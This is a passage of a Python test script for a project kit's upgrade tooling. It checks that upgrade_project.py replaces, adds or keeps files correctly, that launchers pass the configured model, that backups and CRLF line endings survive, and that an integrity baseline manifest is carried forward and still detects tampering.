    bad = [l[:60] for l in rows if not re.match(r"\| \d+ \| (?:RED: |GREEN: )?`timeout --signal=KILL \S+ (?![A-Za-z_]\w*=)[A-Za-z<]", l)]
    sec = re.search(r"\n## BACKUP\n(.*?)\n## ", tpl, re.S)  # S-56
    bk = [l for l in sec.group(1).splitlines() if l.startswith("`")] if sec else []
    bkbad = [l[:60] for l in bk if not re.match(r"`timeout --signal=KILL \d+ (?![A-Za-z_]\w*=)[A-Za-z]", l)]
    check("card template (S-43, S-56): all 8 command rows and both BACKUP lines start with `timeout --signal=KILL <sec> <command>`", len(rows) == 8 and not bad and len(bk) == 2 and not bkbad, (len(rows), bad, bk, bkbad))


NEEDS_HISTORY = ("u1", "u15", "u2", "u3", "u4", "u5", "u6", "u8", "u9", "u13", "u14", "u16", "u17", "u7", "c1", "c2", "c3", "c4", "c8", "c6", "c9", "c5", "c7",
                 "u10", "u11", "u12")   # the section_upgrade cases that install an older kit version out of the kit's git log
NO_HISTORY = "the kit folder has no .git (a zip or a plain copy): no older version to take from the git log"


def section_launchers(work, genv):
    """The section_upgrade cases that need no kit history: u18, u19, p2 (with S-122, S-125, S-126), p1, u20."""
    INIT, SETUP, py = str(KIT / "init_project.py"), str(KIT / "setup_project.py"), sys.executable
    if os.name == "nt":
        e_dd = {k: v for k, v in os.environ.items() if k != "AW_KIT_HOME"}
        r_00 = subprocess.run(["cmd", "/c", str(KIT / "upgrade_kit.cmd")], stdin=subprocess.DEVNULL, capture_output=True, text=True,
                              encoding="utf-8", errors="replace", timeout=60, env=e_dd)
        check("u18 upgrade_kit.cmd double-clicked in the kit folder (no project folder) says to drag the project folder onto it and exits 1",
              r_00.returncode == 1 and "drag the project folder onto upgrade_kit.cmd" in r_00.stdout and "KIT-UPGRADE" not in r_00.stdout, r_00.stdout[-300:])
    else:
        skip("u18 upgrade_kit.cmd without a project folder", "cmd.exe exists only on Windows")

    bare = [f"{c.name}:{i}" for c in sorted(KIT.glob("*.cmd")) for i, ln in enumerate(c.read_text(encoding="utf-8", errors="replace").splitlines(), 1)
            if re.match(r"\s*%PY%\s", ln)]
    check("u19 every %PY% line of the kit launchers starts with `call` (a python.cmd shim first on PATH ends a batch file that runs it bare: measured, u17 stopped after the dry-run)",
          not bare, bare)

    # p2: setup_project.py installs START_PLAN.cmd, UPGRADE_KIT.cmd and START_PLAN_PROMPT.md (forbidding cards)
    SP = work / "setup_plan_test"
    SP.mkdir(parents=True, exist_ok=True)
    rc_sp, out_sp = sh([py, "-B", SETUP, str(SP), "setup_plan_test"], cwd=SP, env=genv)
    spp = SP / ".hermes/START_PLAN_PROMPT.md"
    spp_txt = spp.read_text(encoding="utf-8") if spp.is_file() else ""
    check("p2 setup_project.py installs START_PLAN.cmd, UPGRADE_KIT.cmd and .hermes/START_PLAN_PROMPT.md (which forbids writing cards/queues and points to START_ARCHITECT.cmd)",
          rc_sp == 0 and (SP / "START_PLAN.cmd").is_file() and (SP / "UPGRADE_KIT.cmd").is_file()
          and spp.is_file() and "Never write cards, queues" in spp_txt and "START_ARCHITECT.cmd" in spp_txt, (rc_sp, spp_txt[:200]))
    check("S-122 setup_project.py: the generated START_PLAN_PROMPT.md names the card model as MODEL_CARDS from tools/kit.env on both lines (PIPELINE and /model line), no `CARD ENGINEER = claude-opus-5-5`, no `/model line = ` with claude-opus-5-5, no hard-coded model",
          rc_sp == 0 and "CARD ENGINEER = claude-opus-5-5" not in spp_txt and "/model line = `claude-opus-5-5" not in spp_txt
          and "CARD ENGINEER = `tools/kit.env` MODEL_CARDS at EFFORT_DEFAULT/EFFORT_HARD" in spp_txt and "/model line = `<tools/kit.env MODEL_CARDS> " in spp_txt, ascii(spp_txt[spp_txt.find("PIPELINE"):][:260]))
    spp_lines = [l for l in spp_txt.splitlines() if l.startswith(("PIPELINE:", "FINISH:"))]
    check("S-125 setup_project.py: the generated START_PLAN_PROMPT.md PIPELINE line names the strategist as MODEL_PLAN at EFFORT_PLAN from tools/kit.env, and neither the PIPELINE nor the FINISH line holds a `claude-` model name",
          rc_sp == 0 and len(spp_lines) == 2 and "STRATEGIST = you, `tools/kit.env` MODEL_PLAN at EFFORT_PLAN" in spp_lines[0]
          and not any("claude-" in l for l in spp_lines), ascii(spp_lines))
    spp_r1 = [l for l in spp_txt.splitlines() if l.startswith("1. every Chain id")]
    check("S-126 setup_project.py: the generated START_PLAN_PROMPT.md route-1 line holds the P-31 accept-scope clause (`audit <ID> --check`, `P-31`), the FINISH line holds `the launcher passes it`, and neither the PIPELINE nor the FINISH line holds a `claude-` model name",
          rc_sp == 0 and len(spp_r1) == 1 and "audit <ID> --check" in spp_r1[0] and "P-31" in spp_r1[0]
          and len(spp_lines) == 2 and "the launcher passes it" in spp_lines[1] and not any("claude-" in l for l in spp_lines), ascii(spp_r1 + spp_lines[1:]))

    # p1: start_plan.cmd passes -m from MODEL_PLAN, and when empty falls back to default model
    fbin = work / "fakebin_plan"
    fbin.mkdir(exist_ok=True)
    (fbin / "hermes.cmd").write_bytes(b'@echo off\r\n>"%AW_FAKE_OUT%" echo %*\r\n')
    path_ = str(fbin) + os.pathsep + str(Path(py).parent) + os.pathsep + os.environ.get("PATH", "")
    fout = work / "fake_plan_out.txt"
    def run_plan_cmd(extra=None):
        fout_i = work / f"fake_plan_{len(os.listdir(work))}.txt"
        e_ = {k_: v_ for k_, v_ in os.environ.items() if not k_.startswith("AW_")}
        e_.update({"PATH": path_, "AW_FAKE_OUT": str(fout_i)})
        e_.update(extra or {})
        e_["NODEFAULTCURRENTDIRECTORYINEXEPATH"] = "1"
        subprocess.run(["cmd", "/c", str(SP / "START_PLAN.cmd")], cwd=str(SP), env=e_, stdin=subprocess.DEVNULL, capture_output=True, timeout=60)
        return fout_i.read_text(encoding="utf-8", errors="replace").strip() if fout_i.exists() else ""
    p_def = run_plan_cmd()
    ke_sp = (SP / "tools/kit.env").read_text(encoding="utf-8")
    (SP / "tools/kit.env").write_text(ke_sp.replace("MODEL_PLAN=", "MODEL_PLAN=claude-opus-5-5"), encoding="utf-8", newline="\n")
    p_set = run_plan_cmd()
    check("p1 START_PLAN.cmd passes -m from MODEL_PLAN in tools/kit.env (claude-opus-5-5), and when MODEL_PLAN is empty falls back to the default model (claude-sonnet-5-6)",
          "-m claude-sonnet-5-6" in p_def and "START_PLAN_PROMPT.md" in p_def
          and "-m claude-opus-5-5" in p_set and "START_PLAN_PROMPT.md" in p_set, (p_def, p_set))

    # u20 (S-09): a same-version kit hotfix (aw.py changed after the KIT_VERSION X commit, still X) is REPLACE on the next upgrade, not LOCAL
    hk = work / "u20_kit"
    shutil.copytree(KIT, hk, ignore=shutil.ignore_patterns(".git", "__pycache__", "*.pyc"))
    hgit = lambda *a: subprocess.run(["git", "-C", str(hk), "-c", "user.name=T", "-c", "user.email=t@e", "-c", "core.autocrlf=false", *a], check=True, capture_output=True, env=genv)
    (hk / "payload/.aw/KIT_VERSION").write_text("2.99.1\n", encoding="utf-8", newline="\n")
    hgit("init", "-q"); hgit("add", "-A"); hgit("commit", "-q", "-m", "X")
    (hk / "payload/tools/aw.py").write_bytes((hk / "payload/tools/aw.py").read_bytes() + b"# same-version hotfix\n")
    hgit("commit", "-q", "-am", "hotfix, still X")
    p20 = work / "upg_u20"
    subprocess.run([py, "-I", "-B", str(hk / "init_project.py"), str(p20), "--name", "u20", "--lang", "bg", "--owner", "Owner"], check=True, capture_output=True)
    subprocess.run(["git", "-C", str(p20), "init", "-q"], check=True, env=genv)
    subprocess.run(["git", "-C", str(p20), "add", "-A"], check=True, env=genv)
    subprocess.run(["git", "-C", str(p20), "-c", "user.name=T", "-c", "user.email=t@e", "commit", "-q", "-m", "init"], check=True, env=genv)
    (hk / "payload/.aw/KIT_VERSION").write_text("2.99.2\n", encoding="utf-8", newline="\n")
    (hk / "payload/tools/aw.py").write_bytes((hk / "payload/tools/aw.py").read_bytes() + b"# the 2.99.2 change\n")
    hgit("commit", "-q", "-am", "Y")
    rc20, out20 = sh([py, "-I", "-B", str(hk / "upgrade_project.py"), str(p20)])
    check("u20 upgrade_project.py (S-09): a project installed from a kit commit that changed tools/aw.py after the KIT_VERSION 2.99.1 commit (still 2.99.1) gets `REPLACE tools/aw.py` and `local=0` on the 2.99.2 upgrade",
          rc20 == 0 and "REPLACE tools/aw.py" in out20.splitlines() and "KIT-UPGRADE PLAN from=2.99.1 to=2.99.2" in out20 and " local=0 " in out20, [x for x in out20.splitlines() if not x.startswith("SAME ")])


def section_upgrade(work):
    """M-06 (2.9.0): upgrade_project.py (u1-u16) and start_plan.cmd / START_PLAN_PROMPT.md (p1-p2); 2.9.1: upgrade_kit.cmd from the kit folder (u17-u18)."""
    CUR = (KIT / "payload/.aw/KIT_VERSION").read_text(encoding="utf-8").strip()
    import hashlib, io, tarfile, zipfile
    UPG = str(KIT / "upgrade_project.py")
    INIT = str(KIT / "init_project.py")
    SETUP = str(KIT / "setup_project.py")
    py = sys.executable
    cfg = work / "upg_gitconfig"
    cfg.write_text("[user]\n\tname = Test\n\temail = t@e.invalid\n", encoding="utf-8", newline="\n")
    genv = {"GIT_CONFIG_GLOBAL": str(cfg)}
    section_launchers(work, genv)
    if not (KIT / ".git").exists():   # the same test as upgrade_project.git_versions()
        for cid in NEEDS_HISTORY:
            skip(f"{cid} upgrade of an installed project", NO_HISTORY)
        return

    def export_ver(ver, dst):
        shas = subprocess.check_output(["git", "-C", str(KIT), "log", "--format=%h", "--", "payload/.aw/KIT_VERSION"], text=True).split()
        sha = next(h for h in shas if subprocess.check_output(["git", "-C", str(KIT), "show", f"{h}:payload/.aw/KIT_VERSION"], text=True).strip() == ver)
        dst.mkdir(parents=True, exist_ok=True)
        ar = subprocess.run(["git", "-C", str(KIT), "archive", sha], capture_output=True, check=True)
        import io, tarfile
        with tarfile.open(fileobj=io.BytesIO(ar.stdout)) as tf:
            tf.extractall(dst, filter="data")
        return sha

    def make_old(ver, name, crlf=False, commit=True):
        ok = work / f"oldkit_{ver}_{name}"
        if not ok.exists():
            export_ver(ver, ok)
        p = work / f"upg_{name}"
        subprocess.run([py, "-I", "-B", str(ok / "init_project.py"), str(p), "--name", name, "--lang", "bg", "--owner", "Owner"], check=True, capture_output=True)
        if crlf:
            for f in p.rglob("*"):
                if f.is_file():
                    b = f.read_bytes().replace(b"\r\n", b"\n").replace(b"\n", b"\r\n")
                    f.write_bytes(b)
        subprocess.run(["git", "-C", str(p), "init", "-q"], check=True, env=genv)
        if commit:
            subprocess.run(["git", "-C", str(p), "add", "-A"], check=True, env=genv)
            subprocess.run(["git", "-C", str(p), "-c", "user.name=T", "-c", "user.email=t@e", "commit", "-q", "-m", "init"], check=True, env=genv)
        return p

    def tree_sha(root):
        h = hashlib.sha256()
        for f in sorted((x for x in root.rglob("*") if x.is_file() and ".git" not in x.parts), key=lambda x: x.relative_to(root).as_posix()):
            h.update(f.relative_to(root).as_posix().encode() + b"\0" + hashlib.sha256(f.read_bytes()).digest())
        return h.hexdigest()

    hist = subprocess.check_output(["git", "-C", str(KIT), "log", "-p", "--format=", "--", "payload/.aw/KIT_VERSION"], text=True)
    OLDV = "2.6.4" if "+2.6.4" in hist else min(re.findall(r"^\+(2\.\d+\.\d+)$", hist, re.M), key=lambda v: tuple(map(int, v.split("."))))  # a public copy has a shorter history
    P1 = make_old(OLDV, "u_main")
    # Customize kit.env and STATE files to verify u5 and u6
    ke0 = (P1 / "tools/kit.env").read_text(encoding="utf-8")
    ke0 = re.sub(r"(?m)^TEST_CMD=.*$", "TEST_CMD=python3 -m unittest discover -s custom_tests", ke0)
    ke0 = re.sub(r"(?m)^COUNT_REGEX=.*$", lambda _: "COUNT_REGEX=Ran ([0-9]+) custom", ke0)
    (P1 / "tools/kit.env").write_text(ke0, encoding="utf-8", newline="\n")
    (P1 / ".hermes/plans/WORKLOG.md").write_text("# custom worklog\n", encoding="utf-8", newline="\n")
    (P1 / ".aw/ratchet.json").write_text('{"min_tests": 42}\n', encoding="utf-8", newline="\n")
    # Customize one engine file (findings_lint.py) to test u3 LOCAL, remove review_pack.py to test u4 ADD
    (P1 / "tools/findings_lint.py").write_bytes((P1 / "tools/findings_lint.py").read_bytes() + b"\n# local patch\n")
    local_bytes = (P1 / "tools/findings_lint.py").read_bytes()
    (P1 / "tools/review_pack.py").rename(P1 / "tools/review_pack.py.off")
    if (P1 / "tools/effort.py").is_file():  # 2.8.0 and later ship it: take it away so u4 still proves ADD
        (P1 / "tools/effort.py").rename(P1 / "tools/effort.py.off")
    # Add START_ARCHITECT.cmd with local edit to test u16 LOCAL launcher
    (P1 / "START_ARCHITECT.cmd").write_text("@echo off\nrem local launcher\n", encoding="utf-8", newline="\n")
    old_aw_bytes = (P1 / "tools/aw.py").read_bytes()
    old_ke_bytes = (P1 / "tools/kit.env").read_bytes()
    state_before = {rel: (P1 / rel).read_bytes() for rel in (".hermes/plans/WORKLOG.md", ".hermes/plans/PLAN_latest.md", ".hermes/plans/AUDIT_LEDGER.md", ".aw/ratchet.json", ".aw/frozen.txt")}

    # u1: dry-run writes nothing
    sha0 = tree_sha(P1)
    rc_dry, out_dry = sh([py, "-I", "-B", UPG, str(P1)])
    check("u1 upgrade_project.py dry-run writes nothing (tree sha before == after) and prints KIT-UPGRADE PLAN",
          rc_dry == 0 and tree_sha(P1) == sha0 and f"KIT-UPGRADE PLAN from={OLDV} to={CUR}" in out_dry, out_dry[-300:])

    # u15: init_project.py --check before apply prints ENV missing_keys= and LAUNCHER missing= before KIT-CHECK
    rc_chk0, out_chk0 = sh([py, "-I", "-B", INIT, "--check", str(P1)])
    chk0_lines = [x.strip() for x in out_chk0.strip().splitlines() if not x.startswith("FIX:")]
    check("u15 init_project.py --check prints ENV missing_keys=<n> and LAUNCHER missing=<n> right before the unchanged last KIT-CHECK line",
          rc_chk0 == 1 and len(chk0_lines) >= 3 and chk0_lines[-3].startswith("ENV missing_keys=%d" % (17 if OLDV == "2.6.4" else 14))
          and chk0_lines[-2].startswith("LAUNCHER missing=3") and chk0_lines[-1].startswith("KIT-CHECK engine_same="), chk0_lines[-4:])

    # Apply upgrade on P1
    rc_ap, out_ap = sh([py, "-I", "-B", UPG, str(P1), "--apply"])
    # u2: REPLACE on equal old render
    check("u2 upgrade_project.py --apply replaces untouched old engine files (REPLACE tools/aw.py, .hermes/prompts/ARCHITECT.md)",
          rc_ap == 0 and "REPLACE tools/aw.py" in out_ap and (P1 / "tools/aw.py").read_bytes() == (KIT / "payload/tools/aw.py").read_bytes()
          and "Owner" in (P1 / ".hermes/prompts/ARCHITECT.md").read_text(encoding="utf-8"), out_ap[-300:])
    # u3: LOCAL engine file untouched + staged in kit_stage/
    check("u3 LOCAL engine file is untouched and the new version is staged in kit_stage/",
          "LOCAL tools/findings_lint.py" in out_ap and (P1 / "tools/findings_lint.py").read_bytes() == local_bytes
          and (P1 / "kit_stage/tools/findings_lint.py").read_bytes() == (KIT / "payload/tools/findings_lint.py").read_bytes(), out_ap[-300:])
    # u4: ADD missing engine tool
    check("u4 ADD installs missing engine tools (tools/effort.py, tools/review_pack.py)",
          "ADD tools/effort.py" in out_ap and "ADD tools/review_pack.py" in out_ap
          and (P1 / "tools/effort.py").read_bytes() == (KIT / "payload/tools/effort.py").read_bytes()
          and (P1 / "tools/review_pack.py").read_bytes() == (KIT / "payload/tools/review_pack.py").read_bytes(), out_ap[-300:])
    # u5: kit.env new keys added, existing lines byte-for-byte
    ke1 = (P1 / "tools/kit.env").read_bytes()
    ke1_txt = ke1.decode("utf-8")
    check("u5 tools/kit.env gets the missing keys while existing lines (PROJECT_NAME, TEST_CMD, COUNT_REGEX) stay byte-for-byte",
          ke1.startswith(old_ke_bytes) and "TEST_CMD=python3 -m unittest discover -s custom_tests\n" in ke1_txt
          and "COUNT_REGEX=Ran ([0-9]+) custom\n" in ke1_txt and "PROJECT_NAME=u_main\n" in ke1_txt
          and all(f"\n{k}=" in ke1_txt for k in ("EFFORT_DEFAULT", "EFFORT_HARD", "EFFORT_WORKER", "OWNER", "REPLY_LANG", "KIT_HOME", "MODEL_PLAN")), ke1_txt[-300:])
    # u6: STATE files untouched
    check("u6 STATE files (WORKLOG, PLAN_latest, AUDIT_LEDGER, ratchet.json, frozen.txt) are untouched byte-for-byte",
          all((P1 / rel).read_bytes() == b for rel, b in state_before.items()))
    # u8: backup zip holds old bytes of replaced files and kit.env
    zfiles = list((P1 / ".hermes/plans/backups").glob(f"KIT-{OLDV}-*.zip"))
    z_aw, z_ke = (zipfile.ZipFile(zfiles[0]).read("tools/aw.py"), zipfile.ZipFile(zfiles[0]).read("tools/kit.env")) if zfiles else (b"", b"")
    check("u8 backup zip in .hermes/plans/backups/KIT-<old>-<date>.zip holds the old bytes of replaced files and tools/kit.env",
          len(zfiles) == 1 and z_aw == old_aw_bytes and z_ke == old_ke_bytes, [z.name for z in zfiles])
    # u9: second --apply prints zeros
    rc_ap2, out_ap2 = sh([py, "-I", "-B", UPG, str(P1), "--apply"])
    check("u9 second --apply is idempotent (replace=0 add=0 keys=0)",
          rc_ap2 == 0 and "replace=0 add=0 local=2 keys=0" in out_ap2, out_ap2[-200:])
    # u13: no '{{' in any written file
    leftover_ph = [f.relative_to(P1).as_posix() for f in P1.rglob("*") if f.is_file() and ".git" not in f.parts and re.search(rb"\{\{[A-Z_][A-Z0-9_]*\}\}", f.read_bytes())]
    check("u13 no written file in the upgraded project contains an unfilled '{{' placeholder", not leftover_ph, leftover_ph)
    # u14: .aw/KIT_VERSION is ordered last in the action list and holds the kit version
    act_lines = [ln for ln in out_ap.splitlines() if ln.startswith(("REPLACE ", "ADD ", "LOCAL ", "SAME "))]
    check("u14 .aw/KIT_VERSION is processed last and updated to the kit version",
          bool(act_lines) and act_lines[-1].endswith(" .aw/KIT_VERSION") and (P1 / ".aw/KIT_VERSION").read_text(encoding="utf-8").strip() == CUR, act_lines[-3:])
    # u16: launchers ADD and LOCAL
    check("u16 launchers: missing START_PLAN.cmd/START_WORKER.cmd/UPGRADE_KIT.cmd are ADDed, edited START_ARCHITECT.cmd is LOCAL + staged",
          "ADD START_PLAN.cmd" in out_ap and "ADD START_WORKER.cmd" in out_ap and "ADD UPGRADE_KIT.cmd" in out_ap
          and "LOCAL START_ARCHITECT.cmd" in out_ap and (P1 / "kit_stage/START_ARCHITECT.cmd").is_file()
          and (P1 / "START_PLAN.cmd").is_file() and (P1 / "UPGRADE_KIT.cmd").is_file(), out_ap[-300:])

    # u17, u18 (2.9.1): a 2.8.4-or-older project has no UPGRADE_KIT.cmd yet, so the kit's own upgrade_kit.cmd takes the project folder as %1
    if os.name == "nt":
        e_dd = {k: v for k, v in os.environ.items() if k != "AW_KIT_HOME"}
        Pdd = make_old("2.8.4", "u_drag")
        r_dd = subprocess.run(["cmd", "/c", str(KIT / "upgrade_kit.cmd"), str(Pdd)], stdin=subprocess.DEVNULL, capture_output=True, text=True,
                              encoding="utf-8", errors="replace", timeout=300, env=e_dd)
        check("u17 upgrade_kit.cmd in the kit folder upgrades the project folder dragged onto it (%1): dry-run, then --apply, KIT_VERSION = the kit's",
              "KIT-UPGRADE PLAN from=2.8.4" in r_dd.stdout and "KIT-UPGRADE DONE from=2.8.4" in r_dd.stdout
              and (Pdd / ".aw/KIT_VERSION").read_text(encoding="utf-8").strip() == CUR and (Pdd / "UPGRADE_KIT.cmd").is_file(), (r_dd.returncode, r_dd.stdout[-400:]))
    else:
        skip("u17 upgrade_kit.cmd drag-and-drop", "cmd.exe exists only on Windows")

    # u7: CRLF project stays CRLF
    Pcrlf = make_old("2.8.1", "u_crlf", crlf=True)
    rc_c, out_c = sh([py, "-I", "-B", UPG, str(Pcrlf), "--apply"])
    aw_crlf = (Pcrlf / "tools/aw.py").read_bytes()
    ke_crlf = (Pcrlf / "tools/kit.env").read_bytes()
    check("u7 CRLF project stays CRLF across replaced files, added files and tools/kit.env",
          rc_c == 0 and b"\r\n" in aw_crlf and b"\n" not in aw_crlf.replace(b"\r\n", b"")
          and b"\r\n" in ke_crlf and b"\n" not in ke_crlf.replace(b"\r\n", b""), out_c[-200:])

    # c1-c5 (S-172, D-121): --apply carries the baseline sha of pristine REPLACEd paths and nothing else
    import json
    prevs = sorted({v for v in re.findall(r"^\+(2\.\d+\.\d+)$", hist, re.M) if tuple(map(int, v.split("."))) < tuple(map(int, CUR.split(".")))}, key=lambda v: tuple(map(int, v.split("."))))
    # S-228 2a (AUD-196): PV is the newest older release that differs from the current payload in at least one frozen-core file the upgrade
    # REPLACEs (decided by comparing the files); a release that changes only defaults has nothing to carry from its direct predecessor
    sys.path.insert(0, str(KIT))
    from init_project import is_engine

    def core_differs(ver):
        ok = work / f"oldkit_{ver}_pv"
        if not ok.exists():
            export_ver(ver, ok)
        for src in sorted((KIT / "payload").rglob("*")):
            rel = src.relative_to(KIT / "payload").as_posix()
            old = ok / "payload" / rel
            if (src.is_file() and old.is_file() and is_engine(rel)
                    and (rel.startswith(("tools/", ".hermes/prompts/", ".aw/checks.d/")) or rel == ".hermes/plans/TASK_CARD.template.md")
                    and old.read_bytes().replace(b"\r\n", b"\n") != src.read_bytes().replace(b"\r\n", b"\n")):
                return True
        return False

    PV = next((v for v in reversed(prevs) if core_differs(v)), None)
    if PV is None:
        for nm in ("c1", "c2", "c3", "c4", "c5", "c6", "c8", "c9"):
            check(f"{nm} baseline carry (S-172)", False, "no older version differs from the current payload in a frozen-core file the upgrade REPLACEs")
    else:

        def carry_proj(name, tamper=False, baseline=True, rel_t=None, add_keys=True):
            p = make_old(PV, name)
            if add_keys:   # S-236: a key the upgrade would append changes tools/kit.env, which is not a carry (case c8); c1..c6 judge the carry alone
                ke = p / "tools/kit.env"
                have = set(re.findall(r"(?m)^([A-Z_][A-Z0-9_]*)=", ke.read_text(encoding="utf-8")))
                want = re.findall(r"(?m)^([A-Z_][A-Z0-9_]*)=", (KIT / "payload/tools/kit.env").read_text(encoding="utf-8"))
                ke.write_bytes(ke.read_bytes() + "".join(f"{k}=\n" for k in want if k not in have).encode("utf-8"))
            else:   # c8 needs keys to append whatever version PV is: from 2.9.16 on the old project already has them
                ke = p / "tools/kit.env"
                ke.write_bytes(re.sub(rb"(?m)^(?:" + "|".join(NEW_ENV_KEYS).encode() + rb")=.*\r?\n", b"", ke.read_bytes()))
            for src in sorted((KIT / "payload/tools").glob("*.py")):
                if not (p / "tools" / src.name).exists():
                    (p / "tools" / src.name).write_bytes(src.read_bytes())
            if baseline:
                rcb, ob = aw(p, "integrity", "--write-baseline", "--i-am-architect")
                if tamper:
                    bt = (p / ".aw/baseline.json").read_bytes().decode("utf-8")
                    mm = re.search(r'(' + re.escape('"' + rel_t + '"') + r'\s*:\s*")[0-9a-f]{64}', bt)
                    (p / ".aw/baseline.json").write_bytes((bt[:mm.start()] + mm.group(1) + "0" * 64 + bt[mm.end():]).encode("utf-8"))
            return p

        P_c = carry_proj("u_carry")
        b0 = (P_c / ".aw/baseline.json").read_bytes()
        sha_c = tree_sha(P_c)
        rc_cd, out_cd = sh([py, "-I", "-B", UPG, str(P_c)])
        sha_d = tree_sha(P_c)
        rc_c1, out_c1 = sh([py, "-I", "-B", UPG, str(P_c), "--apply"])
        b1 = (P_c / ".aw/baseline.json").read_bytes()
        j0, j1 = json.loads(b0), json.loads(b1)
        rci, oi = aw(P_c, "integrity")
        m_c = re.search(r"BASELINE-CARRY carried=(\d+) skipped=0", out_c1)
        check("c1 (S-172) --apply carries the baseline: pristine REPLACEd paths get their new sha, `aw.py integrity` is OK right after, ceilings/floor/version/keys/EOL bytes are unchanged, the dry-run writes nothing and prints would-carry",
              rc_cd == 0 and sha_d == sha_c and re.search(r"BASELINE-CARRY would-carry=[1-9]\d* skipped=0", out_cd) is not None
              and m_c is not None and int(m_c.group(1)) >= 1 and rci == 0 and oi.startswith("INTEGRITY OK")
              and {k: v for k, v in j1.items() if k != "manifest"} == {k: v for k, v in j0.items() if k != "manifest"}
              and list(j1["manifest"]) == list(j0["manifest"]) and j1["manifest"] != j0["manifest"]
              and b1.count(b"\r\n") == b0.count(b"\r\n") and b1.count(b"\n") == b0.count(b"\n"), (out_c1[-300:], oi[-200:]))
        zc = list((P_c / ".hermes/plans/backups").glob(f"KIT-{PV}-*.zip"))
        check("c2 (S-172) the backup zip stores the old .aw/baseline.json bytes when the carry changes it",
              len(zc) == 1 and ".aw/baseline.json" in zipfile.ZipFile(zc[0]).namelist() and zipfile.ZipFile(zc[0]).read(".aw/baseline.json") == b0, [z.name for z in zc])
        # S-180 (AUD-174): tamper a path c1's carry really changed (derived, never a fixed name); none changed => c3 fails, no fallback
        rel_t = next((k for k in sorted(j0["manifest"]) if j0["manifest"][k] != j1["manifest"].get(k)), None)
        P_t = carry_proj("u_carry_tamper", tamper=rel_t is not None, rel_t=rel_t)
        rc_t, out_t = sh([py, "-I", "-B", UPG, str(P_t), "--apply"])
        rit, oit = aw(P_t, "integrity")
        check("c3 (S-172) a manifest value that is not the pre-upgrade sha (tamper) is skipped: named in BASELINE-CARRY, value untouched, integrity still FROZEN-CHANGED on it",
              rel_t is not None and rc_t == 0 and re.search(r"BASELINE-CARRY carried=\d+ skipped=[1-9]\d* .*" + re.escape(rel_t), out_t) is not None
              and json.loads((P_t / ".aw/baseline.json").read_bytes())["manifest"][rel_t] == "0" * 64
              and "FROZEN-CHANGED " + rel_t in oit, (rel_t, out_t[-300:], oit[-200:]))
        P_n = carry_proj("u_carry_none", baseline=False)
        had_bl = (P_n / ".aw/baseline.json").exists()
        rc_n, out_n = sh([py, "-I", "-B", UPG, str(P_n), "--apply"])
        check("c4 (S-172) a project without .aw/baseline.json gets none and prints carried=0",
              not had_bl and rc_n == 0 and not (P_n / ".aw/baseline.json").exists() and "BASELINE-CARRY carried=0 skipped=0" in out_n, (had_bl, out_n[-300:]))
        P_k = carry_proj("u_carry_keys", add_keys=False)
        rc_k, out_k = sh([py, "-I", "-B", UPG, str(P_k), "--apply"])
        rik, oik = aw(P_k, "integrity")
        check("c8 (S-236) an upgrade that appends new keys to tools/kit.env keeps --write-baseline in NEXT, and integrity names tools/kit.env as changed until then",
              rc_k == 0 and "KEY PROFILE_CARDS" in out_k and re.search(r"^NEXT: .*--write-baseline", out_k, re.M) is not None
              and rik != 0 and "FROZEN-CHANGED tools/kit.env" in oik, (out_k[-300:], oik[-200:]))
        nx_c = [ln for ln in out_c1.splitlines() if ln.startswith("NEXT:")]
        nx_t = [ln for ln in out_t.splitlines() if ln.startswith("NEXT:")]
        # c6 (S-337, D-238): an ADDed tools/* file the manifest did not have is recorded; c9: one the manifest had keeps its value
        P_a = carry_proj("u_carry_add", baseline=False)
        (P_a / "tools/review_pack.py").unlink()
        aw(P_a, "integrity", "--write-baseline", "--i-am-architect")
        rc_a, out_a = sh([py, "-I", "-B", UPG, str(P_a), "--apply"])
        man_a = json.loads((P_a / ".aw/baseline.json").read_bytes())["manifest"]
        ria, oia = aw(P_a, "integrity")
        check("c6 (S-337) --apply records an ADDed tools/* file the manifest did not have: added>=1, its sha in the manifest, no --write-baseline in NEXT, integrity OK",
              rc_a == 0 and "ADD tools/review_pack.py" in out_a and re.search(r"BASELINE-CARRY carried=\d+ skipped=0 added=[1-9]", out_a) is not None
              and man_a.get("tools/review_pack.py") == hashlib.sha256((P_a / "tools/review_pack.py").read_bytes()).hexdigest()
              and re.search(r"^NEXT: (?!.*--write-baseline)", out_a, re.M) is not None and ria == 0 and oia.startswith("INTEGRITY OK"), (out_a[-400:], oia[-200:]))
        P_g = carry_proj("u_carry_gone", baseline=False)
        (P_g / "tools/review_pack.py").write_bytes(b"# the project's older file\n")
        aw(P_g, "integrity", "--write-baseline", "--i-am-architect")
        (P_g / "tools/review_pack.py").unlink()
        was_g = json.loads((P_g / ".aw/baseline.json").read_bytes())["manifest"]["tools/review_pack.py"]
        rc_g, out_g = sh([py, "-I", "-B", UPG, str(P_g), "--apply"])
        rig, oig = aw(P_g, "integrity")
        check("c9 (S-337) an ADDed path the manifest already had keeps its value: integrity names it and NEXT keeps --write-baseline",
              rc_g == 0 and "ADD tools/review_pack.py" in out_g and json.loads((P_g / ".aw/baseline.json").read_bytes())["manifest"]["tools/review_pack.py"] == was_g
              and re.search(r"^NEXT: .*--write-baseline", out_g, re.M) is not None and rig != 0 and "FROZEN-CHANGED tools/review_pack.py" in oig, (out_g[-400:], oig[-200:]))
        check("c5 (S-172) the NEXT line drops --write-baseline after a clean carry and keeps it when a path was skipped",
              len(nx_c) == 1 and "--write-baseline" not in nx_c[0] and len(nx_t) == 1 and "--write-baseline --i-am-architect" in nx_t[0], (nx_c, nx_t))

    # c7 (S-228, AUD-196): the direct predecessor shares every frozen-core file with this payload, so the carry moves nothing
    c7 = "c7 (AUD-196) an upgrade from the newest older version with no changed frozen-core file carries 0, leaves .aw/baseline.json byte-for-byte and integrity OK"
    if not prevs or prevs[-1] == PV:
        skip(c7, "the newest older version is the carry source of c1..c5 (or there is none)")
    else:
        P_z = make_old(prevs[-1], "u_carry_zero")
        aw(P_z, "integrity", "--write-baseline", "--i-am-architect")
        z0 = (P_z / ".aw/baseline.json").read_bytes()
        rc_zd, out_zd = sh([py, "-I", "-B", UPG, str(P_z)])
        rc_z, out_z = sh([py, "-I", "-B", UPG, str(P_z), "--apply"])
        riz, oiz = aw(P_z, "integrity")
        check(c7, rc_zd == 0 and "BASELINE-CARRY would-carry=0 skipped=0" in out_zd and rc_z == 0 and "BASELINE-CARRY carried=0 skipped=0" in out_z
              and (P_z / ".aw/baseline.json").read_bytes() == z0 and riz == 0 and oiz.startswith("INTEGRITY OK"), (prevs[-1], out_zd[-300:], out_z[-300:], oiz[-200:]))

    # u10, u11, u12: the three refusals (no commit, unknown version, newer target)
